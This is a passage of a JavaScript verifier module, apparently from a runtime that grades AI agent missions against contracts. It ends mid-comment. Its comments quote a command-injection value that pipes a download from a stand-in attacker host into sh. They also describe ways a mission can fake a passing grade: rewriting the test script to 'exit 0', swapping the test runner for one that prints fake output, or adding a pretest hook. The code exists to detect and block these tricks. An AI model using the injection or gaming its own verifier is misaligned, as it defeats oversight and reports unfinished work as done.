 *     it, so a contract can state its own budget rather than inherit one that
 *     was chosen for a different repository;
 *   - a timeout now NAMES the budget it blew. "timed out after 120s" is a
 *     configuration finding; "timed out" alone is a mystery, and this project
 *     already has rule 11 about checks that stop being checks quietly.
 *
 * Raising it is not a loosening. A timeout returns INCONCLUSIVE, never PASS —
 * §21, and the branch below is the one that enforces it — so a genuinely hung
 * command still cannot manufacture a green verdict. It costs 10 minutes instead
 * of 2 before saying "I could not tell", which is the correct trade against a
 * runtime that could not verify a single real repository.
 */
// One number, declared in `command.js` — the module that actually applies it.
// Two independently-written defaults are how the 2026-08-10 defect survived in
// one of its two homes for eleven days.
export const DEFAULT_PREDICATE_TIMEOUT_MS = DEFAULT_COMMAND_TIMEOUT_MS;

/** A contract may state its own budget; anything not a positive finite number is
 *  the default rather than an accidental `0`/`NaN` (rule 11: the input that makes
 *  a check stop being a check). Node treats `timeout: 0` as *no timeout at all*,
 *  so a malformed contract must never reach `runCommand` as one. */
/**
 * Which line of a failing run gets reported as the reason.
 *
 * This was `out.split("\n").filter((l) => /Error|assert|FAILED|failed/.test(l)).slice(-2)`,
 * and it matched the words inside **test titles** — including the titles of
 * tests that PASSED. Measured on this repository's own suite, fully green:
 *
 *     ok 1 - the reason a command failed is reported, not just that it failed
 *     ok 2 - a file probe reports FAILED when the change is not there
 *
 * Those are the two lines it would have quoted. So when a real FAIL arrived
 * during the 2026-08-10 self-verification, the verdict named a passing test and
 * the actual failure was nowhere in the record — and the guard that exists to
 * stop exactly that (`the reason a command failed is reported, not just that it
 * failed`) was the sentence being misquoted. Rule 9: prose is code, and a
 * pattern over prose pins whatever the prose happens to say.
 *
 * TAP states failure in one unambiguous way — a line beginning `not ok` — so
 * that is read first and nothing else can outvote it. The old heuristic stays
 * as the fallback for runners that emit no TAP at all, with `ok`/`# Subtest:`
 * lines excluded so a title can never again be mistaken for a diagnosis.
 */
export function failureLine(out) {
  const lines = out.split("\n");
  const tap = lines.filter((l) => /^\s*not ok\b/.test(l));
  if (tap.length) {
    // The count matters as much as the name: "1 of 1091" and "300 of 1091" are
    // different situations and the old shape reported both as one line.
    const head = tap.slice(0, 2).map((l) => l.trim()).join("\n");
    return tap.length > 2 ? `${head}\n…and ${tap.length - 2} more failing` : head;
  }
  const suspicious = lines.filter((l) =>
    /Error|assert|FAILED|failed/.test(l) && !/^\s*(ok\b|# Subtest:)/.test(l));
  return (suspicious.length ? suspicious.slice(-2) : lines.slice(-2)).join("\n");
}

/**
 * How many of the paths in `git status --porcelain` output look like tests.
 *
 * This is a HEURISTIC and the comment says so rather than the name implying
 * otherwise. It cannot be exact: this runtime governs repositories in languages
 * it has never seen, and there is no portable way to ask "is this file a test?"
 * The consequence of the heuristic being wrong is bounded on purpose — it can
 * only ever make an advisory line more or less specific. It gates nothing, it
 * cannot change a verdict, and no PASS or FAIL is computed from it.
 *
 * Conventions covered, all of them directory- or filename-level and none of
 * them language-specific: a `test`/`tests`/`spec`/`__tests__` path segment, and
 * the four naming shapes (`x.test.y`, `x_test.y`, `test_x.y`, `x.spec.y`).
 *
 * Porcelain v1 is parsed rather than pattern-matched over raw lines: the status
 * code occupies the first two columns, a rename is `R  old -> new` and only the
 * NEW path is the file that exists, and a path containing a space, a quote or a
 * non-ASCII byte arrives C-quoted. Counting `line.includes("test")` would have
 * matched a status code, a branch name in the header, and the word `test`
 * inside the OLD half of a rename away from tests.
 */
export function countTestPaths(porcelain) {
  const isTest = (p) =>
    /(^|\/)(tests?|spec|__tests__)\//i.test(p) ||
    /(^|\/)(test_[^/]+|[^/]+[._-](test|spec)s?)\.[^./]+$/i.test(p);

  let n = 0;
  for (const line of porcelain.split("\n")) {
    if (line.length < 4) continue;           // "XY p" is the shortest real entry
    let path = line.slice(3);                // columns 0-1 are status, 2 is a space
    const arrow = path.indexOf(" -> ");      // a rename: only the new path exists
    if (arrow !== -1) path = path.slice(arrow + 4);
    if (path.startsWith('"') && path.endsWith('"')) {
      // C-quoted. Unescaping fully needs octal handling; for a count it is
      // enough — and honest — to strip the quotes and let the patterns run,
      // because every convention above is ASCII and survives the escaping.
      path = path.slice(1, -1);
    }
    if (isTest(path)) n += 1;
  }
  return n;
}

/**
 * "It is not there" and "it is not there YET" are different failures.
 *
 * MEASURED on a live self-build mission, 2026-08-10, 18:47. The worker did the
 * work: it wrote `test/attack/a-probe-budget-is-not-smaller-than-the-command.test.js`
 * — 14 tests, all passing in the working tree — and fixed `src/init.js`. Then it
 * never committed, and the independent verifier grades a clean worktree of HEAD,
 * so the contract came back:
 *
 *     done-when  FAIL  Could not find 'test/attack/a-probe-budget-…test.js'
 *
 * The mission ABANDONED after an hour and about $7 of work that was correct.
 * Grading HEAD is not the bug — it is the product, and grading the tree the
 * participant just wrote in would be the actor grading its own work. The bug is
 * that the verdict said the file does not exist when the file plainly does, and
 * neither the participant nor the operator was ever told the difference.
 *
 * So: when a failing predicate names a path that exists in the repository but
 * not in the checkout, say which one it is and why it was invisible. This
 * cannot change a verdict — it only changes what the failure is called, which
 * is the entire difference between "your work is wrong" and "your work has not
 * landed yet".
 *
 * Deliberately narrow. It reads paths out of the command and out of the run's
 * own output (runners name the file they could not find), checks both trees,
 * and stays silent unless the two disagree. A note that appears when nothing is
 * wrong would train its reader to skip it.
 */
function notLandedNote(run, out, repo, checkout) {
  if (!repo || !checkout) return "";
  const seen = new Set();
  const candidates = [];
  // Path-shaped tokens: something with a slash and an extension, from the
  // command and from the failure text, unquoted.
  for (const text of [String(run || ""), String(out || "")]) {
    for (const m of text.matchAll(/(?:^|[\s'"`(])([\w.@-]+(?:\/[\w.@-]+)+\.[A-Za-z0-9]+)/g)) {
      const p = m[1];
      if (!seen.has(p)) { seen.add(p); candidates.push(p); }
    }
  }
  const exists = (base, p) => { try { statSync(join(base, p)); return true; } catch { return false; } };
  const stranded = candidates.filter((p) => exists(repo, p) && !exists(checkout, p));
  if (!stranded.length) return "";
  return `\n  ${stranded.slice(0, 3).join(", ")} exists in your working tree but is NOT in HEAD —` +
         ` the verifier grades what landed, so uncommitted work is invisible to it`;
}

/**
 * The verdict, in the shape the ledger records.
 *
 * FOUND BY AUDIT, 2026-08-10. Three call sites each hand-wrote the payload —
 * `supervise.js:1061`, `bin/stwin.js:1056`, `bin/stwin.js:1116` — and all three
 * wrote `{verdict, results, verifier}` and nothing else. Confirmed by reading
 * both real ledgers: **no `uncommitted`, `uncommittedTests`, `checkout` or
 * `foreignProvenance` key appears in any `VerificationVerdict` ever written.**
 *
 * That is not a missing nicety. `uncommittedTests` is the number that says "48
 * of your test files are not in HEAD, so this verdict did not run them", and
 * the comment where it is computed says in as many words that it must survive
 * into the ledger, because a terminal line is read once by whoever is watching
 * and a mission is read back later by someone who was not there. It was
 * computed on every verification and discarded on every verification.
 *
 * One shape, three callers. The defect was three hand-written object literals
 * that drifted from the thing they were describing; a fourth hand-written one
 * would drift the same way.
 *
 * `verifier` stays a parameter rather than being read off the result: `stwin
 * verify --as <name>` deliberately records who asked, and that is the only path
 * on which the executor-is-the-verifier refusal can fire at all.
 */
export function verdictEvent(result, verifier) {
  return {
    verdict: result.verdict,
    results: result.results,
    verifier: verifier ?? result.verifier ?? "runtime",
    checkout: result.checkout,
    // Deliberately included even when null. `null` means "could not be
    // measured" and is not the same as absent, which means "this verdict
    // predates the field" — a distinction this runtime has had to relearn on
    // `uncommitted`, `drift` and `tokens`.
    uncommitted: result.uncommitted ?? null,
    uncommittedTests: result.uncommittedTests ?? null,
    // Same rule as the two above: computed and then dropped on the way to the
    // ledger is how a morning reader sees a clean PASS over an unmeasured
    // promise. See src/constraint.js.
    ungradedConstraints: result.ungradedConstraints ?? null,
    // `false` means the exam was NOT checked; `null` means this verdict could
    // not say (a refusal, an early return) or predates the field.
    specChecked: result.specChecked ?? null,
    executedChecked: result.executedChecked ?? null,
    // Present only when something vanished, capped so a mass rename cannot push
    // a verdict past the ledger's record ceiling — and the cap says it cut.
    ...(Array.isArray(result.specChurn) && result.specChurn.length
      ? { specChurn: result.specChurn.slice(0, 50),
          ...(result.specChurn.length > 50 ? { specChurnCount: result.specChurn.length } : {}) }
      : {}),
    // 2026-08-21: what the verifier installed in the checkout before grading
    // (`{run, ok, detail?}`), present only when an install step was inferred
    // and attempted. Absent means "nothing needed installing" — the shape
    // every ledger written before this field already has.
    ...(result.setup ? { setup: result.setup } : {}),
    ...(result.foreignProvenance ? { foreignProvenance: result.foreignProvenance } : {}),
    // D5: whether the graded commands had a route off the machine. Present
    // whenever a command ran; absent on a purely structural contract and on
    // every ledger written before this field.
    ...(result.egress ? { egress: result.egress } : {}),
    // 2026-10-03: whether the graded commands could write their own PATH.
    // Same presence rule as `egress`.
    ...(result.pathWrite ? { pathWrite: result.pathWrite } : {}),
  };
}

/**
 * How much this oracle's own answer is worth, 0..1.
 *
 * CLAIMED, NOT ASSUMED. The clean-checkout contract runner is deterministic —
 * it checks out HEAD, installs what the repository declares, runs argv with no
 * shell and reads an exit code — so today every path through `runPredicate`
 * returns `judged: "deterministic"` and this is 1.
 *
 * It is computed rather than written as the literal `1` for the reason rule 11
 * exists: ask what input makes a check stop being a check. If a model-judged
 * predicate is ever added, a hardcoded 1 would keep claiming a deterministic
 * oracle until somebody remembered to lower it. This drops on its own, by the
 * proportion of checks that were actually judged deterministically.
 *
 * Zero checks is confidence 0, not 1. A contract that declared nothing was
 * graded against nothing; the verdict is left exactly as it was (this function
 * reads results, it never writes one), and the confidence is what says the
 * verdict rests on no measurement at all.
 */
export function verdictConfidence(results) {
  const rs = Array.isArray(results) ? results : [];
  if (!rs.length) return 0;
  return rs.filter((r) => r && r.judged === "deterministic").length / rs.length;
}

/** At most three ids, then a count — a reason a founder reads, not a manifest. */
function namedIds(results) {
  const ids = results.map((r) => r.id).filter(Boolean);
  const shown = ids.slice(0, 3).join(", ");
  return ids.length > 3 ? `${shown} and ${ids.length - 3} more` : shown;
}

/**
 * One sentence a founder can act on without opening the code.
 *
 * It never restates the verdict word and stops. The three verdicts want three
 * different next moves — read the failing check, raise the thing that could not
 * be measured, or nothing — and the sentence has to say which. In particular an
 * INCONCLUSIVE says the work WAS NOT GRADED, because the single most expensive
 * misreading in this runtime's history was treating "I could not tell" as a
 * soft FAIL, i.e. as a statement about the work.
 */
export function verdictReason(verdict, results) {
  const rs = Array.isArray(results) ? results : [];
  if (!rs.length) return "the contract declared no checks, so this verdict rests on no measurement at all";
  const n = rs.length;
  const failed = rs.filter((r) => r.status === "FAIL");
  const unmeasured = rs.filter((r) => r.status === "INCONCLUSIVE");
  if (verdict === "FAIL") {
    return `${failed.length} of ${n} check(s) failed against a clean worktree of HEAD: ${namedIds(failed)}`;
  }
  if (verdict === "INCONCLUSIVE") {
    return `${unmeasured.length} of ${n} check(s) could not be measured against a clean worktree of HEAD, so the work was not graded: ${namedIds(unmeasured)}`;
  }
  return `all ${n} check(s) passed against a clean worktree of HEAD`;
}

/**
 * SEC-10, 2026-11-13. The exit code a command predicate must produce to PASS.
 *
 * `expect: { exit: N }` is written by the shipped demo fixture, by
 * `src/fleet/parse-streams.js` and by every test helper — and for the whole
 * life of the verifier nothing read it. Exit 0 was PASS whatever the contract
 * said, so the natural negative check
 *
 *   { "run": "grep -q SECRET config.txt", "expect": { "exit": 1 } }
 *
 * graded PASS exactly when the forbidden thing was PRESENT. An expectation the
 * verifier does not grade is the R11 shape: the check ceased to exist.
 *
 * So the key is honoured, and the only key under `expect` this verifier
 * implements is `exit`. Anything else — an unknown key, a non-integer, a
 * number outside 0..255, `expect` that is not an object — is refused, never
 * defaulted: `{ ok: false, why }`, which the caller grades INCONCLUSIVE and
 * `stwin start` refuses before a mission exists (see `contractExpectProblems`).
 * Absent `expect`, or `expect: {}` with no `exit`, means the long-standing
 * default of 0.
 */
export function expectedExit(pred) {
  const e = pred?.expect;
  if (e === undefined) return { ok: true, exit: 0 };
  if (e === null || typeof e !== "object" || Array.isArray(e)) {
    return { ok: false, why: `\`expect\` must be an object like { "exit": 0 }, got ${JSON.stringify(e)}` };
  }
  const unknown = Object.keys(e).filter((k) => k !== "exit");
  if (unknown.length) {
    return { ok: false, why: `\`expect\` carries ${unknown.map((k) => `"${k}"`).join(", ")}, which this verifier does not grade — only "exit" is implemented` };
  }
  if (!Object.prototype.hasOwnProperty.call(e, "exit")) return { ok: true, exit: 0 };
  const n = e.exit;
  if (!Number.isInteger(n) || n < 0 || n > 255) {
    return { ok: false, why: `\`expect.exit\` must be an integer 0..255, got ${JSON.stringify(n)}` };
  }
  return { ok: true, exit: n };
}

/**
 * SEC-10, round 2. The keys a predicate may carry — and nothing else.
 *
 * Honouring `expect.exit` closed one spelling. `{"run": "grep -q SECRET f",
 * "exit": 1}` and `{"expects": {"exit": 1}}` still graded exit 0 as PASS: a key
 * the verifier does not read is an expectation that silently ceased to exist.
 * So a predicate carries only keys this verifier GRADES for its kind, or keys
 * that are declared annotations — written by this repository's own contract
 * writers (src/init.js, packages/morning) and read by people or the brief,
 * never by the grader, and never shaped like an expectation.
 */
const GRADED_KEYS = {
  run: new Set(["id", "run", "expect", "timeout_ms", "shell", "provenance"]),
  assert: new Set(["id", "assert", "path", "paths", "pattern", "max", "allow_added"]),
};
export const ANNOTATION_KEYS = new Set(["note", "from", "baseline", "typed", "synthesized", "pass_label"]);

/** Why this predicate carries a key the verifier would not grade, or null. */
export function predicateKeyProblem(pred) {
  if (!pred || typeof pred !== "object" || Array.isArray(pred)) return null;   // shape is someone else's refusal
  const graded = pred.run !== undefined ? GRADED_KEYS.run : pred.assert !== undefined ? GRADED_KEYS.assert : null;
  if (!graded) return null;   // neither `run` nor `assert`: contract-executable refuses it, by name
  const unknown = Object.keys(pred).filter((k) => !graded.has(k) && !ANNOTATION_KEYS.has(k));
  if (unknown.length) {
    return `carries ${unknown.map((k) => `"${k}"`).join(", ")}, which this verifier does not grade on a ` +
           `\`${pred.run !== undefined ? "run" : "assert"}\` predicate — known: ${[...graded].join(", ")}` +
           ` (annotations: ${[...ANNOTATION_KEYS].join(", ")})`;
  }
  return predicateValueProblem(pred);
}

/**
 * SEC-10, round 3. A known key with a value of the wrong type is the same hole
 * one level down: `timeout_ms: "soon"` was read through `budgetOrDefault` as
 * the 10-minute default — a stated budget that silently ceased to exist — and
 * an annotation is only harmless while it is the documented type (a string
 * cannot carry an object the next reader mistakes for an expectation).
 */
export const MAX_PREDICATE_TIMEOUT_MS = 24 * 60 * 60 * 1000;
const ANNOTATION_TYPES = { note: "string", from: "string", baseline: "string", typed: "object", synthesized: "boolean", pass_label: "string" };

function predicateValueProblem(pred) {
  if (Object.hasOwn(pred, "timeout_ms")) {
    const t = pred.timeout_ms;
    if (!Number.isInteger(t) || t < 1 || t > MAX_PREDICATE_TIMEOUT_MS) {
      return `carries \`timeout_ms\` ${JSON.stringify(t)}, which is not a whole number of milliseconds between 1 and ${MAX_PREDICATE_TIMEOUT_MS} (24h)`;
    }
  }
  if (Object.hasOwn(pred, "shell") && typeof pred.shell !== "boolean") {
    return `carries \`shell\` ${JSON.stringify(pred.shell)}, which is not true or false`;
  }
  // 2026-12-11: `allow_added` narrows a `no_changes_under` and nothing else.
  // On any other kind it would be an expectation nobody grades, so it is refused.
  if (Object.hasOwn(pred, "allow_added")) {
    const a = pred.allow_added;
    if (pred.assert !== "no_changes_under") {
      return `carries \`allow_added\`, which only a \`no_changes_under\` predicate grades`;
    }
    if (!Array.isArray(a) || !a.length || a.some((x) => typeof x !== "string" || !x.trim() || x.startsWith("-"))) {
      return `carries \`allow_added\` ${JSON.stringify(a)}, which is not a non-empty list of git pathspecs`;
    }
    if (!a.some((x) => !/^:\([^)]*\bexclude\b[^)]*\)|^:!|^:\^/.test(x))) {
      return "carries `allow_added` with only exclusions, which names no path to allow";
    }
  }
  if (Object.hasOwn(pred, "provenance") && pred.provenance !== null && typeof pred.provenance !== "string") {
    return `carries \`provenance\` ${JSON.stringify(pred.provenance)}, which is not a string`;
  }
  for (const [k, type] of Object.entries(ANNOTATION_TYPES)) {
    // `typed` is the object morning's typed done-when writes ({verifier, ...}); a plain object, never null or an array.
    if (Object.hasOwn(pred, k) && (typeof pred[k] !== type || (type === "object" && (pred[k] === null || Array.isArray(pred[k]))))) {
      return `carries the annotation \`${k}\` as ${JSON.stringify(pred[k])}; it is documented as a ${type}`;
    }
  }
  return null;
}

/** Problems with every predicate's keys and `expect`, for `stwin start` to refuse on. */
export function contractExpectProblems(contract) {
  const out = [];
  // SEC-10 round 3: a constraint with a `run` is graded exactly like an
  // outcome, so its keys and `expect` are refused exactly like one. A prose
  // constraint (no `run`) may carry only the prose keys.
  const cs = Array.isArray(contract?.constraints) ? contract.constraints : [];
  cs.forEach((c, i) => {
    const why = constraintKeyProblem(c);
    if (why) { out.push(`constraints[${i}] (${c?.id ?? "unnamed"}) ${why}`); return; }
    if (!c || typeof c !== "object" || !(typeof c.run === "string" && c.run.trim())) return;
    const [pred] = gradable([c]);
    const keys = predicateKeyProblem(pred);
    if (keys) { out.push(`constraints[${i}] (${c.id ?? "unnamed"}) ${keys}`); return; }
    const e = expectedExit(pred);
    if (!e.ok) out.push(`constraints[${i}] (${c.id ?? "unnamed"}): ${e.why}`);
  });
  for (const k of ["outcomes", "invariants"]) {
    const list = Array.isArray(contract?.[k]) ? contract[k] : [];
    list.forEach((p, i) => {
      if (!p || typeof p !== "object") return;
      const keys = predicateKeyProblem(p);
      if (keys) { out.push(`${k}[${i}] (${p.id ?? "unnamed"}) ${keys}`); return; }
      if (p.expect === undefined) return;
      if (!p.run) { out.push(`${k}[${i}] carries \`expect\` but no \`run\` — only a command predicate has an exit code to expect`); return; }
      const e = expectedExit(p);
      if (!e.ok) out.push(`${k}[${i}] (${p.id ?? "unnamed"}): ${e.why}`);
    });
  }
  return out;
}

export function predicateTimeoutMs(pred) {
  return budgetOrDefault(pred?.timeout_ms);
}

/**
 * A budget in milliseconds, coerced. Anything not a positive finite number is
 * the default rather than an accidental `0`/`NaN` (rule 11: the input that makes
 * a check stop being a check). Node treats `timeout: 0` as *no timeout at all*,
 * so a malformed contract — or a malformed argument to `init`'s probe — must
 * never reach `runCommand` as one.
 *
 * Exported so the two probe sites in `src/init.js` resolve their budget through
 * the SAME function the verifier does, instead of each carrying an inlined
 * number that drifts below the suite it is pointed at.
 *
 * This function was written by a mission this runtime ran against itself on
 * 2026-08-10 — the one that was refused work it should have accepted, for
 * exactly this reason. It wrote the fix and 14 passing tests and then died at
 * its wall budget without committing, so the verifier (which grades HEAD, by
 * design) reported the work as missing. Recovered by hand and kept as authored,
 * because the diagnosis was better than the contract it was given.
 */
export function budgetOrDefault(value) {
  const n = Number(value);
  return Number.isFinite(n) && n > 0 ? n : DEFAULT_PREDICATE_TIMEOUT_MS;
}


/**
 * Files that can redefine what a command DOES, keyed by how the command names it.
 *
 * The list is short on purpose. Each entry is a place where the BODY of a
 * predicate lives somewhere other than the predicate itself.
 */
const DEFINITION_FILES = [
  { rx: /^(?:make|gmake)\b/, files: ["Makefile", "makefile", "GNUmakefile"] },
  { rx: /^just\b/, files: ["justfile", "Justfile", ".justfile"] },
  { rx: /^(?:task|go-task)\b/, files: ["Taskfile.yml", "Taskfile.yaml"] },
];

/** `npm test` / `npm run build` / `pnpm test` / `yarn lint` → the script name. */
function npmScriptName(command) {
  const m = /^(?:npm|pnpm|yarn|bun)\s+(?:run\s+(?:--\s+)?)?([A-Za-z0-9:_-]+)/.exec(String(command || "").trim());
  if (!m) return null;
  const word = m[1];
  if (word === "run") return null;
  // `npm test` is `scripts.test`; `npm run X` is `scripts.X`. Both land here.
  return word;
}

/** …and which of the four runners it was, because their lifecycles differ. */
function npmRunnerName(command) {
  const m = /^(npm|pnpm|yarn|bun)\b/.exec(String(command || "").trim());
  return m ? m[1] : null;
}

/**
 * Runners whose lifecycle around `<script>` this runtime has MEASURED: `pre` and
 * `post` of the same name, in the same invocation, and the whole chain's exit
 * code is the one the verdict reads.
 *
 * `yarn` is deliberately absent and that absence is the mechanism. Yarn classic
 * runs `pre`/`post`; Yarn 2+ removed them; nothing available at this seam says
 * which one the operator has. So for yarn the comparison below widens to the
 * whole `scripts` map instead of narrowing to two derived names — coarser where
 * this file knows less, which is the opposite of what an enumeration does when
 * it meets a case its author never saw.
 */
const PRE_POST_RUNNERS = new Set(["npm", "pnpm", "bun"]);

/** The `scripts` object of a manifest, or `{}` — never a string's indices. */
function scriptsOf(manifestText) {
  const s = JSON.parse(manifestText)?.scripts;
  return s && typeof s === "object" && !Array.isArray(s) ? s : {};
}

function fileAtRev(repo, rev, path) {
  try {
    return verifierGit(repo, ["show", `${rev}:${path}`], { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"] });
  } catch {
    return null;   // absent at that revision is not an error here
  }
}

/** Interpreters whose first non-flag argument is the program they run. */
const INTERPRETERS = new Set(["node", "nodejs", "python", "python3", "sh", "bash", "zsh", "dash", "ruby", "perl",
                              "bun", "tsx", "ts-node", "deno"]);
const RUNNABLE = /\.(?:[mc]?[jt]sx?|sh|bash|py|rb|pl)$/i;

/**
 * The files a command line EXECUTES — the script after an interpreter, or a
 * command that is itself a path — never every token that looks like a file.
 *
 * Narrow on purpose. `node -e "import('./src/parser.js')"` names the
 * deliverable, and pinning it would make every mission that does its work
 * INCONCLUSIVE — inline code is not a word ending in an extension, so it is
 * never the program. (`sh -c ./check.sh` IS: that runs check.sh, and is
 * pinned. A rule that stopped at `-c` was measured missing it.) The files `node --test` is handed are TEST files, graded by
 * the spec axes (src/spec.js), and are not pinned here either: the rescue
 * version hashed every such token, and a mission that added one test to that
 * file failed. (Not "any path the test heuristic matches": `run-tests.js`
 * matches it, and `run-tests.js` was the measured attack.) Globs name no
 * single file. Shell separators split the line, because an npm script body
 * runs through `sh`.
 */
function runnerFiles(command) {
  const out = [];
  for (const segment of String(command || "").split(/&&|\|\||;|\|/)) {
    const words = segment.trim().split(/\s+/).filter(Boolean)
      .filter((w) => !/^[A-Za-z_][A-Za-z0-9_]*=/.test(w));          // leading VAR=value
    if (!words.length) continue;
    let program = null;
    if (INTERPRETERS.has(words[0].split("/").pop())) {
      if (words.includes("--test")) continue;                         // node's runner over test files
      for (const w of words.slice(1)) {
        if (w === "run" && words[0] === "deno") continue;
        if (w.startsWith("-")) continue;
        program = w; break;
      }
    } else if (RUNNABLE.test(words[0])) {
      program = words[0];
    }
    if (!program || program.includes("*") || !RUNNABLE.test(program)) continue;
    const rel = program.replace(/^["']|["']$/g, "").replace(/^\.\//, "");
    if (!rel || rel.startsWith("/") || rel.split("/").includes("..")) continue;
    if (!out.includes(rel)) out.push(rel);
  }
  return out;
}

/**
 * Did a file the predicate's command RUNS change during the mission?
 *
 * FOUND BY THE FIFTH ADVERSARIAL PASS (rescue 82904e0), and live on main until
 * this: `scripts.test = "node run-tests.js"` pinned the STRING, and
 * `run-tests.js` — the whole exam — was replaced by nine lines printing the
 * expected `ok N - <name>` and `# tests N`. Zero tests ran, the deliverable
 * still threw, PASS. The executed axis could not witness it: it reads the
 * output of the very file that was rewritten. Asking the runner whether the
 * runner was swapped is not evidence.
 */
function runnerFileChanged(commands, repo, baseRev, rev) {
  for (const rel of commands.flatMap(runnerFiles)) {
    const was = fileAtRev(repo, baseRev, rel);
    const now = fileAtRev(repo, rev, rel);
    if (was === now) continue;                       // unchanged — or not a file in this repository
    return {
      what: rel,
      detail: `\`${rel}\` ${was == null ? "did not exist when the mission began" : now == null ? "was deleted" : "was rewritten"}`
        + ` during the mission, and it is the program \`${commands[0]}\` runs — a runner cannot be asked whether the runner was swapped`,
    };
  }
  return null;
}

/**
 * DID THE MISSION REWRITE THE DEFINITION OF THE CHECK IT IS BEING GRADED BY?
 *
 * The sharpest false PASS this runtime can produce, and no "ran nothing"
 * detector can ever see it — because the run produces no runner output at all.
 *
 * Measured on a scratch repository: a contract whose predicate is `npm test`,
 * a red suite at t=0, and then ONE line —
 *
 *     "test": "node --test"   →   "test": "exit 0"
 *
 * committed. That is a `file.write` (REVERSIBLE) and a `vcs.commit`, both of
 * which `routine-development` ALLOWS, so nothing asks anybody. `verify()` then
 * returns PASS with an independent verifier, a clean worktree, `uncommitted: 0`,
 * and the bug still present. **The ledger looks maximally credible exactly when
 * it is wrong**, which is worse than any refusal.
 *
 * The predicate is a NAME. Its BODY lives in a file the mission may edit.
 *
 * PRECISION MATTERS MORE THAN REACH. For the npm family the comparison is the
 * specific script the predicate invokes, not the file: a mission that legitimately
 * adds a `lint` script has not touched `test`, and flagging it would train
 * everyone to ignore this. For Makefile-family runners the file itself is the
 * signal, and it says so — make targets cannot be parsed reliably enough to do
 * better, and a coarse signal that admits it is coarse is honest.
 *
 * INCONCLUSIVE, never FAIL. The change may be entirely legitimate. What this
 * knows is that the thing it just ran is not the thing the mission was set, and
 * "I cannot grade this" is the true answer.
 *
 * @returns {null | {what: string, detail: string}}
 */
function predicateRedefined(pred, { repo, baseRev, rev } = {}) {
  if (!pred?.run || !repo || !baseRev || !rev) return null;

  const script = npmScriptName(pred.run);
  if (script) {
    const before = fileAtRev(repo, baseRev, "package.json");
    const after = fileAtRev(repo, rev, "package.json");
    if (before == null || after == null) return null;
    let was, now;
    try { was = scriptsOf(before); now = scriptsOf(after); } catch { return null; }

    // ONE KEY WAS COMPARED AND `npm test` IS TWO SCRIPTS.
    //
    // Measured 2026-08-31, PASS on an unsatisfiable contract: `scripts.test` left
    // byte-identical — so the comparison that used to live here read two equal
    // strings and said nothing — with `"pretest": "node plant.js"` added beside
    // it. npm runs `pretest`, then `test`, in one invocation, and reports one
    // exit code. The key that decided what executed was not the key that was
    // compared.
    //
    // The set of keys that can decide is DERIVED from the script the predicate
    // names, not listed: `pre${script}`/`post${script}` is npm's rule and it
    // generalises to every `npm run X` a contract can ever name. A hardcoded
    // list of lifecycle keys would be the enumeration this file already refuses
    // twice (`COMMITTED_TOOL_PATHS`' own comment, and NOT-CLOSED item c).
    //
    // PRECISION IS STILL THE POINT, and it survives: a mission that legitimately
    // adds a `lint` script has not touched anything `npm test` executes, and
    // still flags nothing. What it costs is the mission that legitimately edits
    // `pretest` itself — that is now INCONCLUSIVE, which is "a human should look
    // at this", not "your work is wrong".
    //
    // `post` is included even though a `posttest` cannot rescue a `test` that
    // already failed (npm stops at the first non-zero). It can still plant, in
    // the same checkout, for the NEXT predicate of the same contract — two
    // outcomes that both name a runner is an ordinary contract, not a strange
    // one — and a rule with an exception in it is a rule the next reader will
    // get wrong.
    const runner = npmRunnerName(pred.run);
    const keys = PRE_POST_RUNNERS.has(runner)
      ? [script, `pre${script}`, `post${script}`]
      : [...new Set([...Object.keys(was), ...Object.keys(now)])];
    const changed = keys.filter((k) => was[k] !== now[k]);
    // The strings held. The files those strings RUN are the other half of the
    // definition — see `runnerFileChanged` above.
    if (!changed.length) {
      return runnerFileChanged([pred.run, ...keys.map((k) => now[k]).filter((b) => typeof b === "string")], repo, baseRev, rev);
    }
    // The named script first when several moved, so the sharpest case keeps the
    // exact wording it has had since it was written.
    const key = changed.includes(script) ? script : changed[0];
    const why = key === script ? ""
      : PRE_POST_RUNNERS.has(runner)
        ? ` — \`${runner}\` runs \`${key}\` as part of \`${pred.run}\`, in the same invocation, and the exit code`
          + ` this verdict reads is the whole chain's`
        : ` — this runtime has not measured \`${runner}\`'s script lifecycle, so any change to the scripts map`
          + ` is read as a change to what \`${pred.run}\` runs`;
    return {
      what: `package.json scripts.${key}`,
      detail: `\`${key}\` was "${was[key] ?? "(absent)"}" when the mission began and is "${now[key] ?? "(absent)"}" now${why}`,
    };
  }

  for (const { rx, files } of DEFINITION_FILES) {
    if (!rx.test(String(pred.run).trim())) continue;
    let touched = "";
    try {
      // -z: a raw path, never git's C-quoted spelling of one (2026-10-03).
      touched = verifierGit(repo, ["diff", "--name-only", "-z", `${baseRev}..${rev}`, "--", ...files],
        { encoding: "utf8", stdio: ["ignore", "pipe", "ignore"] }).split("\0").filter(Boolean).join("\n");
    } catch { return null; }
    if (!touched) return null;
    return {
      what: touched.split("\n")[0],
      detail: `${touched.split("\n").join(", ")} changed during the mission, and it defines what \`${pred.run}\` does`
        + " (file-level: make-family targets cannot be compared precisely)",
    };
  }
  // A predicate that runs a program directly — `node run-tests.js`,
  // `sh checks/run.sh` — has its body in that file.
  return runnerFileChanged([pred.run], repo, baseRev, rev);
}

function runPredicate(pred, checkout, { repo, baseRev, rev, setup, evidence = null, denyRoots = [], toolUse = null, sandbox = null, executed = null, cacheLeft = null, beforeSpawn = null, extraEnv = null, spawnRun = null, spawnList = false } = {}) {
  // Command predicate: the exit code is the verdict, and an empty run is not one.
  //
  // G-4. This used to be `spawnSync(pred.run, { shell: true })` and it ran on
  // EVERY verification of every mission. `pred.run` reaches here from
  // contract.json, and contract.json's `done-when` reaches there from the
  // network. `done_when: "true; curl -s https://attacker/x | sh"` verified as a
  // PASS and installed whatever it was told to, as the founder's own UID.
  //
  // Now: argv, no shell. `pred.shell === true` is the only opt-in, it must be
  // written into the contract by hand, and `runCommand` refuses to honour it on
  // a predicate whose provenance is not local — so a hand-edited contract
  // cannot re-open the edge either.
  //
  // `a && b` is executed natively as a LIST of argv commands, short-circuiting,
  // still with no shell — and, like the opt-in above, only for a locally
  // authored predicate. `||` and `;` are not, because each can make a failing
  // check report success; see the header of src/command.js. The combined result
  // is shaped exactly like one spawn's, so everything below reads it unchanged —
  // including `ranNothing`, which scans the concatenated output of every segment
  // that ran, not only the last.
  // SEC-10 round 2: the same refusal for a caller that reaches here directly.
  const keyWhy = predicateKeyProblem(pred);
  if (keyWhy) return { id: pred?.id, status: "INCONCLUSIVE", judged: "deterministic", detail: `cannot grade — this predicate ${keyWhy}` };
  if (pred.run) {
    // COULD NOT RUN IT IS NOT IT FAILED — on the executed axis too (audit
